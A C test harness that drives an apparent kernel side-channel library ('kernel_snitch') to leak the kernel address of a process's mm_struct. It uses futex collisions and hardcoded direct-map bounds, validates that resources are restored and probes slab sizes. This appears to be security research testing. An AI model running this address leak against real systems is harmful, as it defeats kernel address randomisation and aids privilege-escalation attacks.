#include "kernel_snitch_api.h"

#include <dirent.h>
#include <errno.h>
#include <inttypes.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>

#define A301SO_MM_STRUCT_SLAB_SIZE UINT64_C(1024)
#define A301SO_MM_SLAB_ORDER 3U
#define A301SO_DIRECT_MAP_START UINT64_C(0xffffff8000000000)
#define A301SO_PROFILE_DIRECT_MAP_END UINT64_C(0xffffff9000000000)
#define A301SO_CANONICAL_MASK (UINT64_C(0xf) << 56U)
#define A301SO_FUTEX_SPACE_SIZE (UINT64_C(64) << 30U)
#define A301SO_FUTEX_TABLE_SIZE UINT64_C(2048)

struct ks_device_observation {
    struct ks_find_result result;
    uint32_t threads_before;
    uint32_t threads_at_return;
    uint32_t threads_after;
    uint32_t fds_before;
    uint32_t fds_after;
    uint32_t large_mappings_before;
    uint32_t large_mappings_after;
    int affinity_equal;
    int resource_probe_error;
    uint64_t thread_settle_ns;
};

struct ks_device_config {
    uint32_t mm_slab_order;
    uint32_t thread_count;
    uint32_t collision_count;
    uint32_t waiter_count;
    uint32_t pin_cpu;
    uint32_t possible_cpu_count;
    uint64_t direct_map_start;
    uint64_t direct_map_end;
    uint64_t canonical_address_mask;
    uint64_t canonical_address_value;
};

static const struct ks_device_config A301SO_CONFIG = {
    .mm_slab_order = A301SO_MM_SLAB_ORDER,
    .thread_count = 8U,
    .collision_count = 8U,
    .waiter_count = 1024U,
    .pin_cpu = 0U,
    .possible_cpu_count = 8U,
    .direct_map_start = A301SO_DIRECT_MAP_START,
    .direct_map_end = A301SO_PROFILE_DIRECT_MAP_END,
    .canonical_address_mask = A301SO_CANONICAL_MASK,
    .canonical_address_value = A301SO_CANONICAL_MASK,
};

static uint64_t monotonic_ns(void) {
    struct timespec value;
    if (clock_gettime(CLOCK_MONOTONIC, &value) != 0) return 0U;
    return (uint64_t)value.tv_sec * 1000000000ULL + (uint64_t)value.tv_nsec;
}

static int count_directory_entries(const char *path, uint32_t *count) {
    DIR *directory = opendir(path);
    if (directory == NULL) return -1;
    uint32_t value = 0U;
    struct dirent *entry;
    while ((entry = readdir(directory)) != NULL) {
        if (strcmp(entry->d_name, ".") != 0 && strcmp(entry->d_name, "..") != 0) ++value;
    }
    int close_error = closedir(directory);
    if (close_error != 0) return -1;
    *count = value;
    return 0;
}

static int count_large_mappings(uint32_t *count) {
    FILE *maps = fopen("/proc/self/maps", "re");
    if (maps == NULL) return -1;
    uint32_t value = 0U;
    char line[512];
    while (fgets(line, sizeof(line), maps) != NULL) {
        unsigned long long start = 0U;
        unsigned long long end = 0U;
        if (sscanf(line, "%llx-%llx", &start, &end) == 2 && end >= start &&
            end - start >= A301SO_FUTEX_SPACE_SIZE) {
            ++value;
        }
    }
    int read_error = ferror(maps);
    int close_error = fclose(maps);
    if (read_error != 0 || close_error != 0) return -1;
    *count = value;
    return 0;
}

static int sample_resources(
    uint32_t *threads,
    uint32_t *fds,
    uint32_t *large_mappings,
    cpu_set_t *affinity
) {
    if (count_directory_entries("/proc/self/task", threads) != 0 ||
        count_directory_entries("/proc/self/fd", fds) != 0 ||
        count_large_mappings(large_mappings) != 0 ||
        sched_getaffinity(0, sizeof(*affinity), affinity) != 0) {
        return -1;
    }
    return 0;
}

static int wait_for_thread_baseline(
    uint32_t baseline,
    uint32_t *threads,
    uint64_t *elapsed_ns
) {
    uint64_t start = monotonic_ns();
    if (start == 0U) return -1;
    const struct timespec interval = {.tv_sec = 0, .tv_nsec = 1000000L};
    while (*threads > baseline) {
        uint64_t now = monotonic_ns();
        if (now == 0U || now - start >= UINT64_C(1000000000)) break;
        (void)nanosleep(&interval, NULL);
        if (count_directory_entries("/proc/self/task", threads) != 0) return -1;
    }
    uint64_t end = monotonic_ns();
    if (end == 0U) return -1;
    *elapsed_ns = end - start;
    return 0;
}

static void print_task_snapshot(const char *operation) {
    DIR *directory = opendir("/proc/self/task");
    if (directory == NULL) return;
    struct dirent *entry;
    while ((entry = readdir(directory)) != NULL) {
        if (entry->d_name[0] == '.') continue;
        char path[128];
        int length = snprintf(
            path,
            sizeof(path),
            "/proc/self/task/%s/comm",
            entry->d_name
        );
        if (length <= 0 || (size_t)length >= sizeof(path)) continue;
        FILE *comm = fopen(path, "r");
        if (comm == NULL) continue;
        char name[128] = {0};
        if (fgets(name, sizeof(name), comm) != NULL) {
            name[strcspn(name, "\r\n")] = '\0';
            char state[128] = "State:\tunknown";
            int status_length = snprintf(
                path,
                sizeof(path),
                "/proc/self/task/%s/status",
                entry->d_name
            );
            FILE *status = status_length > 0 && (size_t)status_length < sizeof(path)
                ? fopen(path, "r")
                : NULL;
            if (status != NULL) {
                char status_line[256];
                while (fgets(status_line, sizeof(status_line), status) != NULL) {
                    if (strncmp(status_line, "State:", 6U) == 0) {
                        (void)snprintf(state, sizeof(state), "%s", status_line);
                        state[strcspn(state, "\r\n")] = '\0';
                        break;
                    }
                }
                (void)fclose(status);
            }
            printf(
                "KS_DEVICE operation=%s residual_tid=%s residual_name=%s residual_%s\n",
                operation,
                entry->d_name,
                name,
                state
            );
        }
        (void)fclose(comm);
    }
    (void)closedir(directory);
}

static const char *status_name(uint32_t status) {
    switch (status) {
        case KS_STATUS_FOUND: return "FOUND";
        case KS_STATUS_NOT_FOUND: return "NOT_FOUND";
        case KS_STATUS_INVALID_REQUEST: return "INVALID_REQUEST";
        case KS_STATUS_SYSTEM_ERROR: return "SYSTEM_ERROR";
        case KS_STATUS_DEADLINE: return "DEADLINE";
        case KS_STATUS_CLEANUP_UNKNOWN: return "CLEANUP_UNKNOWN";
        case KS_STATUS_INVALID_ADDRESS: return "INVALID_ADDRESS";
        default: return "UNKNOWN";
    }
}

static const char *stage_name(uint32_t stage) {
    switch (stage) {
        case KS_STAGE_VALIDATE: return "VALIDATE";
        case KS_STAGE_SETUP: return "SETUP";
        case KS_STAGE_COLLISIONS: return "COLLISIONS";
        case KS_STAGE_SCAN: return "SCAN";
        case KS_STAGE_CLEANUP: return "CLEANUP";
        case KS_STAGE_COMPLETE: return "COMPLETE";
        default: return "UNKNOWN";
    }
}

static struct ks_find_request request_for(
    const struct ks_device_config *config,
    uint64_t size,
    uint64_t deadline_ns
) {
    return (struct ks_find_request) {
        .struct_size = sizeof(struct ks_find_request),
        .abi_version = KS_ABI_VERSION,
        .mm_struct_slab_size = size,
        .mm_slab_order = config->mm_slab_order,
        .thread_count = config->thread_count,
        .collision_count = config->collision_count,
        .waiter_count = config->waiter_count,
        .pin_cpu = config->pin_cpu,
        .possible_cpu_count = config->possible_cpu_count,
        .flags = 0U,
        .direct_map_start = config->direct_map_start,
        .direct_map_end = config->direct_map_end,
        .canonical_address_mask = config->canonical_address_mask,
        .canonical_address_value = config->canonical_address_value,
        .deadline_monotonic_ns = deadline_ns,
    };
}

static struct ks_device_observation run_exact_with_bounds(
    const struct ks_device_config *config,
    const char *operation,
    uint64_t size,
    uint64_t timeout_ns,
    uint64_t direct_map_start,
    uint64_t direct_map_end
) {
    struct ks_device_observation observation;
    memset(&observation, 0, sizeof(observation));
    cpu_set_t affinity_before;
    cpu_set_t affinity_after;
    CPU_ZERO(&affinity_before);
    CPU_ZERO(&affinity_after);
    if (sample_resources(
            &observation.threads_before,
            &observation.fds_before,
            &observation.large_mappings_before,
            &affinity_before
        ) != 0) {
        observation.resource_probe_error = 1;
    }
    uint64_t start = monotonic_ns();
    struct ks_find_request request = request_for(
        config,
        size,
        start == 0U ? 1U : start + timeout_ns
    );
    request.direct_map_start = direct_map_start;
    request.direct_map_end = direct_map_end;
    observation.result.struct_size = sizeof(observation.result);
    observation.result.abi_version = KS_ABI_VERSION;
    int transport = ks_find_mm_struct_exact(&request, &observation.result);
    if (sample_resources(
            &observation.threads_at_return,
            &observation.fds_after,
            &observation.large_mappings_after,
            &affinity_after
        ) != 0) {
        observation.resource_probe_error = 1;
    }
    if (observation.threads_before != observation.threads_at_return) {
        print_task_snapshot(operation);
        fflush(stdout);
    }
    observation.threads_after = observation.threads_at_return;
    if (wait_for_thread_baseline(
            observation.threads_before,
            &observation.threads_after,
            &observation.thread_settle_ns
        ) != 0) {
        observation.resource_probe_error = 1;
    }
    observation.affinity_equal = CPU_EQUAL(&affinity_before, &affinity_after) != 0;
    printf(
        "KS_DEVICE operation=%s size=%" PRIu64 " transport=%d status=%s stage=%s "
        "cleanup=%u errno=%d raw=0x%016" PRIx64 " canonical=0x%016" PRIx64 " "
        "elapsed_ns=%" PRIu64 " owner_pid=%" PRIu64 " owner_start=%" PRIu64 " "
        "attempted=%" PRIu64 " table=%" PRIu64 " collisions=%u "
        "threads=%u/%u/%u settle_ns=%" PRIu64 " fds=%u/%u maps64g=%u/%u "
        "affinity=%d probe_error=%d\n",
        operation,
        size,
        transport,
        status_name(observation.result.status),
        stage_name(observation.result.stage),
        observation.result.cleanup_complete,
        observation.result.system_errno,
        observation.result.mm_struct_address,
        observation.result.canonical_mm_struct_address,
        observation.result.elapsed_ns,
        observation.result.owner_pid,
        observation.result.owner_start_time_ticks,
        observation.result.attempted_candidates,
        observation.result.futex_table_size,
        observation.result.collision_count,
        observation.threads_before,
        observation.threads_at_return,
        observation.threads_after,
        observation.thread_settle_ns,
        observation.fds_before,
        observation.fds_after,
        observation.large_mappings_before,
        observation.large_mappings_after,
        observation.affinity_equal,
        observation.resource_probe_error
    );
    fflush(stdout);
    if (transport != 0) observation.result.status = KS_STATUS_SYSTEM_ERROR;
    return observation;
}

static struct ks_device_observation run_exact(
    const struct ks_device_config *config,
    const char *operation,
    uint64_t size,
    uint64_t timeout_ns
) {
    return run_exact_with_bounds(
        config,
        operation,
        size,
        timeout_ns,
        config->direct_map_start,
        config->direct_map_end
    );
}

static int resources_restored(const struct ks_device_observation *observation) {
    return observation->resource_probe_error == 0 && observation->affinity_equal != 0 &&
        observation->threads_before == observation->threads_at_return &&
        observation->threads_before == observation->threads_after &&
        observation->fds_before == observation->fds_after &&
        observation->large_mappings_before == observation->large_mappings_after;
}

static int identity_matches(
    const struct ks_device_observation *observation,
    uint64_t owner_start_time_ticks
) {
    return observation->result.owner_pid == (uint64_t)getpid() &&
        observation->result.owner_start_time_ticks != 0U &&
        observation->result.owner_start_time_ticks == owner_start_time_ticks;
}

static int found_is_valid(const struct ks_device_observation *observation) {
    const struct ks_find_result *result = &observation->result;
    return result->status == KS_STATUS_FOUND && result->stage == KS_STAGE_COMPLETE &&
        result->cleanup_complete != 0U && result->mm_struct_address != 0U &&
        result->canonical_mm_struct_address >= A301SO_DIRECT_MAP_START &&
        result->canonical_mm_struct_address < A301SO_PROFILE_DIRECT_MAP_END &&
        (result->canonical_mm_struct_address & A301SO_CANONICAL_MASK) == A301SO_CANONICAL_MASK &&
        result->futex_table_size == A301SO_FUTEX_TABLE_SIZE && result->collision_count == 8U &&
        result->attempted_candidates != 0U && resources_restored(observation);
}

static int parse_uint32(const char *text, uint32_t *value) {
    if (text[0] == '-') return -1;
    errno = 0;
    char *end = NULL;
    unsigned long parsed = strtoul(text, &end, 0);
    if (errno != 0 || end == text || *end != '\0' || parsed > UINT32_MAX) return -1;
    *value = (uint32_t)parsed;
    return 0;
}

static int parse_uint64(const char *text, uint64_t *value) {
    if (text[0] == '-') return -1;
    errno = 0;
    char *end = NULL;
    unsigned long long parsed = strtoull(text, &end, 0);
    if (errno != 0 || end == text || *end != '\0') return -1;
    *value = (uint64_t)parsed;
    return 0;
}

static int probe_result_is_terminal(
    const struct ks_device_config *config,
    const struct ks_device_observation *observation
) {
    const struct ks_find_result *result = &observation->result;
    if (result->cleanup_complete == 0U || result->collision_count != config->collision_count ||
        result->futex_table_size == 0U || result->system_errno != 0 ||
        !resources_restored(observation)) {
        return 0;
    }
    const uint64_t canonical = (result->mm_struct_address & ~config->canonical_address_mask) |
        (config->canonical_address_value & config->canonical_address_mask);
    const int canonical_in_bounds = canonical >= config->direct_map_start &&
        canonical < config->direct_map_end;
    if (result->status == KS_STATUS_FOUND) {
        return result->stage == KS_STAGE_COMPLETE && result->mm_struct_address != 0U &&
            result->canonical_mm_struct_address == canonical && canonical_in_bounds &&
            (result->canonical_mm_struct_address & config->canonical_address_mask) ==
                config->canonical_address_value &&
            result->attempted_candidates != 0U;
    }
    if (result->status == KS_STATUS_NOT_FOUND) {
        return result->stage == KS_STAGE_SCAN && result->mm_struct_address == 0U &&
            result->canonical_mm_struct_address == 0U && result->attempted_candidates != 0U;
    }
    if (result->status == KS_STATUS_DEADLINE) {
        const int address_is_consistent = result->mm_struct_address == 0U
            ? result->canonical_mm_struct_address == 0U
            : result->canonical_mm_struct_address == canonical;
        return address_is_consistent &&
            (result->stage == KS_STAGE_COLLISIONS || result->stage == KS_STAGE_SCAN);
    }
    if (result->status == KS_STATUS_INVALID_ADDRESS) {
        return result->stage == KS_STAGE_SCAN && result->mm_struct_address != 0U &&
            result->canonical_mm_struct_address == canonical && !canonical_in_bounds &&
            result->attempted_candidates != 0U;
    }
    return 0;
}

static int run_probe_only(int argc, char **argv) {
    if (argc < 5 || argc > 20) {
        fprintf(
            stderr,
            "usage: %s --probe-only <possible-cpu-count> <mm-slab-order> <size> [size...]\n",
            argv[0]
        );
        return 40;
    }
    struct ks_device_config config = A301SO_CONFIG;
    if (parse_uint32(argv[2], &config.possible_cpu_count) != 0 ||
        parse_uint32(argv[3], &config.mm_slab_order) != 0 ||
        config.possible_cpu_count == 0U || config.possible_cpu_count > 256U ||
        config.mm_slab_order > 20U) {
        return 41;
    }
    config.thread_count = config.possible_cpu_count;
    uint64_t candidates[16];
    size_t candidate_count = 0U;
    const uint64_t allocation_size = UINT64_C(4096) << config.mm_slab_order;
    for (int index = 4; index < argc; ++index) {
        uint64_t candidate = 0U;
        if (parse_uint64(argv[index], &candidate) != 0 || candidate == 0U ||
            candidate > (UINT64_C(1) << 20U) || candidate > allocation_size) {
            return 42;
        }
        int duplicate = 0;
        for (size_t existing = 0U; existing < candidate_count; ++existing) {
            if (candidates[existing] == candidate) {
                duplicate = 1;
                break;
            }
        }
        if (!duplicate) candidates[candidate_count++] = candidate;
    }
    const uint64_t second = UINT64_C(1000000000);
    uint64_t owner_start_time_ticks = 0U;
    uint64_t matching_address = 0U;
    uint32_t matching_candidates = 0U;
    uint32_t not_found_candidates = 0U;
    uint32_t inconclusive_candidates = 0U;
    for (size_t index = 0U; index < candidate_count; ++index) {
        struct ks_device_observation attempt = run_exact(
            &config,
            "probeMmStructSlabSize",
            candidates[index],
            20U * second
        );
        if (!probe_result_is_terminal(&config, &attempt) ||
            attempt.result.owner_pid != (uint64_t)getpid() ||
            attempt.result.owner_start_time_ticks == 0U) {
            return 43;
        }
        if (owner_start_time_ticks == 0U) {
            owner_start_time_ticks = attempt.result.owner_start_time_ticks;
        } else if (attempt.result.owner_start_time_ticks != owner_start_time_ticks) {
            return 44;
        }
        if (attempt.result.status == KS_STATUS_FOUND) {
            if (matching_address == 0U) {
                matching_address = attempt.result.canonical_mm_struct_address;
            } else if (attempt.result.canonical_mm_struct_address != matching_address) {
                return 45;
            }
            ++matching_candidates;
        } else if (attempt.result.status == KS_STATUS_NOT_FOUND) {
            ++not_found_candidates;
        } else {
            ++inconclusive_candidates;
        }
    }
    const char *summary_result = inconclusive_candidates != 0U
        ? "INCONCLUSIVE"
        : (matching_candidates == 0U ? "NOT_FOUND" : "CANDIDATE_MATCHES");
    printf(
        "KS_DEVICE operation=probeMmStructSlabSize result=%s matching_candidates=%u "
        "not_found_candidates=%u inconclusive_candidates=%u matching_address=0x%016" PRIx64
        " attempts=%d slab_size_inference=UNPROVEN\n",
        summary_result,
        matching_candidates,
        not_found_candidates,
        inconclusive_candidates,
        matching_address,
        (int)candidate_count
    );
    fflush(stdout);
    return 0;
}

int main(int argc, char **argv) {
    if (argc > 1) {
        if (strcmp(argv[1], "--probe-only") == 0) return run_probe_only(argc, argv);
        fprintf(stderr, "unknown mode: %s\n", argv[1]);
        return 46;
    }
    const uint64_t second = 1000000000ULL;
    struct ks_device_observation exact = run_exact(
        &A301SO_CONFIG,
        "findMmStruct",
        A301SO_MM_STRUCT_SLAB_SIZE,
        30U * second
    );
    if (!found_is_valid(&exact) || !identity_matches(&exact, exact.result.owner_start_time_ticks)) {
        return 10;
    }

    const uint64_t candidates[] = {768U, 832U, 896U, 960U, 1024U};
    uint32_t matching_candidates = 0U;
    int expected_candidate_found = 0;
    for (size_t index = 0U; index < sizeof(candidates) / sizeof(candidates[0]); ++index) {
        struct ks_device_observation attempt = run_exact(
            &A301SO_CONFIG,
            "probeMmStructSlabSize",
            candidates[index],
            20U * second
        );
        if (!resources_restored(&attempt) || !identity_matches(
                &attempt,
                exact.result.owner_start_time_ticks
            )) {
            return 20;
        }
        if (attempt.result.status == KS_STATUS_FOUND) {
            if (!found_is_valid(&attempt) ||
                attempt.result.mm_struct_address != exact.result.mm_struct_address ||
                attempt.result.canonical_mm_struct_address !=
                    exact.result.canonical_mm_struct_address) {
                return 21;
            }
            ++matching_candidates;
            if (candidates[index] == A301SO_MM_STRUCT_SLAB_SIZE) expected_candidate_found = 1;
            continue;
        }
        if (attempt.result.status != KS_STATUS_NOT_FOUND ||
            attempt.result.stage != KS_STAGE_SCAN ||
            attempt.result.cleanup_complete == 0U ||
            attempt.result.attempted_candidates == 0U ||
            attempt.result.futex_table_size != A301SO_FUTEX_TABLE_SIZE ||
            attempt.result.collision_count != 8U) {
            return 22;
        }
    }
    printf(
        "KS_DEVICE operation=probeMmStructSlabSize matching_candidates=%u "
        "expected_sysfs=%" PRIu64 " expected_found=%d\n",
        matching_candidates,
        A301SO_MM_STRUCT_SLAB_SIZE,
        expected_candidate_found
    );
    fflush(stdout);
    if (matching_candidates == 0U || expected_candidate_found == 0) return 23;

    printf(
        "KS_DEVICE operation=probeMmStructSlabSize result=CANDIDATE_MATCHES "
        "slab_size_inference=UNPROVEN expected_sysfs=%" PRIu64 "\n",
        A301SO_MM_STRUCT_SLAB_SIZE
    );
    fflush(stdout);

    struct ks_device_observation collision_deadline = run_exact(
        &A301SO_CONFIG,
        "collisionDeadlineCleanup",
        A301SO_MM_STRUCT_SLAB_SIZE,
        100000000ULL
    );
    if (collision_deadline.result.status != KS_STATUS_DEADLINE ||
        collision_deadline.result.stage != KS_STAGE_COLLISIONS ||
        collision_deadline.result.cleanup_complete == 0U ||
        collision_deadline.result.elapsed_ns > 5U * second ||
        !resources_restored(&collision_deadline) ||
        !identity_matches(&collision_deadline, exact.result.owner_start_time_ticks)) {
        return 30;
    }

    const uint64_t direct_map_midpoint = A301SO_DIRECT_MAP_START +
        (A301SO_PROFILE_DIRECT_MAP_END - A301SO_DIRECT_MAP_START) / 2U;
    const int address_in_lower_half =
        exact.result.canonical_mm_struct_address < direct_map_midpoint;
    struct ks_device_observation scan_deadline = run_exact_with_bounds(
        &A301SO_CONFIG,
        "scanDeadlineCleanup",
        768U,
        4U * second,
        address_in_lower_half ? direct_map_midpoint : A301SO_DIRECT_MAP_START,
        address_in_lower_half ? A301SO_PROFILE_DIRECT_MAP_END : direct_map_midpoint
    );
    if (scan_deadline.result.status != KS_STATUS_DEADLINE ||
        scan_deadline.result.stage != KS_STAGE_SCAN ||
        scan_deadline.result.cleanup_complete == 0U ||
        scan_deadline.result.attempted_candidates == 0U ||
        scan_deadline.result.elapsed_ns > 8U * second ||
        !resources_restored(&scan_deadline) ||
        !identity_matches(&scan_deadline, exact.result.owner_start_time_ticks)) {
        return 31;
    }
    return 0;
}
